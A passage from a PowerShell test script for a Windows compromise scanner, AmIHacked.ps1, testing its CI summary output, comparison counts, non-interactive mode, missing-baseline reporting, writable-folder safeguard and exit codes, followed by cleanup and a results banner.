            -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion,Baseline 2>&1
        $recipeSummary = $null
        try { $recipeSummary = (($output -join "`n") -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
        Assert-True ($null -ne $recipeSummary -and $recipeSummary.verdict -and $null -ne $recipeSummary.critical) "Documented 2>&1 recipe captures and parses the CI summary"
        $cmpDir = Join-Path $testTempDir "reports_compare"
        New-Item -ItemType Directory -Path $cmpDir -Force | Out-Null
        $cmpOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $cmpDir -Offline -CIMode -CompareTo $prevJson -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion,Baseline 2>&1
        $cmpSummary = $null
        try { $cmpSummary = (($cmpOut -join "`n") -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
        Assert-True ($null -ne $cmpSummary.changes -and $cmpSummary.changes.resolved -eq 2 -and ($cmpSummary.changes.new + $cmpSummary.changes.unchanged) -eq $cmpSummary.total) "-CompareTo puts new/unchanged/resolved counts in the CI summary" "$($cmpSummary.changes | ConvertTo-Json -Compress)"
        Assert-True ($recipeSummary.schemaVersion -eq 2 -and $recipeSummary.exports.html -and $null -eq $recipeSummary.exports.json) "The CI summary has a schema version and the paths of the exports it wrote"

        Write-TestHeader "NonInteractive Host"
        $hostExe = (Get-Process -Id $PID).Path
        $niOutputDir = Join-Path $testTempDir "reports_noni"
        New-Item -ItemType Directory -Path $niOutputDir -Force | Out-Null
        $niOutput = & $hostExe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $niOutputDir -Offline `
            -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion,Baseline 2>&1 | Out-String
        Assert-True ($niOutput -match "---AMIHACKED-SUMMARY-JSON---") "Host started with -NonInteractive auto-enables CI mode"

        Write-TestHeader "Missing -BaselinePath"
        $bpOutputDir = Join-Path $testTempDir "reports_bp"
        New-Item -ItemType Directory -Path $bpOutputDir -Force | Out-Null
        & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $bpOutputDir -Offline -CIMode -ExportJson -BaselinePath (Join-Path $testTempDir "missing.json") `
            -SkipModules Processes,Network,Accounts,FileSystem,DefenseEvasion *>&1 | Out-Null
        $bpJson = Get-ChildItem $bpOutputDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Select-Object -First 1
        $bpFindings = if ($bpJson) { (Get-Content $bpJson.FullName -Raw | ConvertFrom-Json).Findings } else { @() }
        Assert-True (@($bpFindings | Where-Object { $_.Title -eq "Baseline File Not Found" }).Count -eq 1) "A -BaselinePath that does not exist is reported"

        Write-TestHeader "Elevated Scan From A Writable Folder"
        $adminNow = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
        $repoWritable = @(Get-NonAdminWriter $repoRoot).Count -gt 0
        $wfDir = Join-Path $testTempDir "reports_writable"
        New-Item -ItemType Directory -Path $wfDir -Force | Out-Null
        $wfSkip = @("Processes", "Network", "Accounts", "FileSystem", "DefenseEvasion", "Baseline")
        $global:LASTEXITCODE = -1
        $wfOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -OutputPath $wfDir -Offline -CIMode -SkipModules $wfSkip *>&1
        $wfExit = $LASTEXITCODE
        $wfText = @($wfOut | ForEach-Object { "$_" }) -join "`n"
        if ($adminNow -and $repoWritable) {
            Assert-True ($wfExit -eq 4 -and $wfText -match "Not scanning" -and $wfText -notmatch "---AMIHACKED-SUMMARY-JSON---" -and @(Get-ChildItem $wfDir -Force).Count -eq 0) "An elevated scan from files non-administrators can change stops before loading anything (exit 4) unless overridden" "exit=$wfExit"
            $wfLeaks = @($wfOut | ForEach-Object { "$_" } | Where-Object { $line = $_; @($identityValues | Where-Object { $line -match ('(?<![A-Za-z0-9_])' + [regex]::Escape($_) + '(?![A-Za-z0-9_])') }).Count -gt 0 })
            Assert-True ($wfLeaks.Count -eq 0) "The refusal message is redacted under -CIMode" "$($wfLeaks.Count) lines"
            $global:LASTEXITCODE = -1
            $ovOut = & "$repoRoot\AmIHacked.ps1" -ConfigPath $testConfigPath -AllowWritableToolFolder -OutputPath $wfDir -Offline -CIMode -ExportJson -SkipModules $wfSkip *>&1
            $ovExit = $LASTEXITCODE
            $ovSummary = $null
            try { $ovSummary = ((@($ovOut | ForEach-Object { "$_" }) -join "`n") -split "---AMIHACKED-SUMMARY-JSON---")[-1].Trim() | ConvertFrom-Json } catch {}
            $ovJson = Get-ChildItem $wfDir -Filter "AmIHacked_*.json" | Where-Object { $_.Name -notlike '*.map.json' } | Select-Object -First 1
            # @() around the whole if: assigning an if unrolls a one-item array, and a lone PSCustomObject has no Count on 5.1
            $ovFinding = @(if ($ovJson) { (Get-Content $ovJson.FullName -Raw | ConvertFrom-Json).Findings | Where-Object { $_.RuleId -eq "AIH-GEN-TOOL-FOLDER-WRITABLE" } })
            Assert-True ($ovExit -eq 3 -and $ovSummary.verdict -eq "INCOMPLETE" -and @($ovSummary.checkErrors) -contains "General/Tool folder" -and $ovFinding.Count -eq 1) "With -AllowWritableToolFolder the scan runs, reports the writable files and ends INCOMPLETE" "exit=$ovExit verdict=$($ovSummary.verdict) findings=$($ovFinding.Count)"
        } elseif (-not $adminNow) {
            Assert-True ($wfExit -ne 4 -and $wfText -match "---AMIHACKED-SUMMARY-JSON---" -and $wfText -notmatch "Not scanning") "A scan without elevation is not stopped by the writable-folder check" "exit=$wfExit"
        } else {
            Write-Host "  [SKIP] Elevated, but no non-administrator can change the repository folder" -ForegroundColor Yellow
        }

        Write-TestHeader "CIMode Exit Code"
        # The scan ran with the mock IOCs in place, so it must report CRITICAL findings and exit 2
        $expectedExit = if ($ciSummary) { (Get-ScanVerdict -Critical $ciSummary.critical -Warning $ciSummary.warning -CheckErrorCount @($ciSummary.checkErrors).Count).ExitCode } else { -99 }
        Assert-True ($ciExit -eq 2 -and $ciExit -eq $expectedExit) "CIMode exit code is 2 for a scan with CRITICAL findings and matches the summary" "exit=$ciExit expected=$expectedExit"
    }
} finally {
    # ── Cleanup (always runs, so a crash cannot leave the test Run keys behind) ──
    if (-not $KeepArtifacts) {
        Write-Host "`n  Cleaning up test artifacts..." -ForegroundColor DarkGray
        foreach ($action in $script:CleanupActions) {
            try { & $action } catch {}
        }
    }
}

# ── Summary ──────────────────────────────────────────────────────────────────

$total = $script:TestsPassed + $script:TestsFailed
Write-Host ""
Write-Host "  ╔══════════════════════════════════════════╗" -ForegroundColor $(if ($script:TestsFailed -eq 0) { "Green" } else { "Red" })
Write-Host "  ║   TEST RESULTS: $($script:TestsPassed)/$total passed$(if ($script:TestsFailed -gt 0) { ", $($script:TestsFailed) FAILED" })              ║" -ForegroundColor $(if ($script:TestsFailed -eq 0) { "Green" } else { "Red" })
Write-Host "  ╚══════════════════════════════════════════╝" -ForegroundColor $(if ($script:TestsFailed -eq 0) { "Green" } else { "Red" })
Write-Host ""

exit $script:TestsFailed
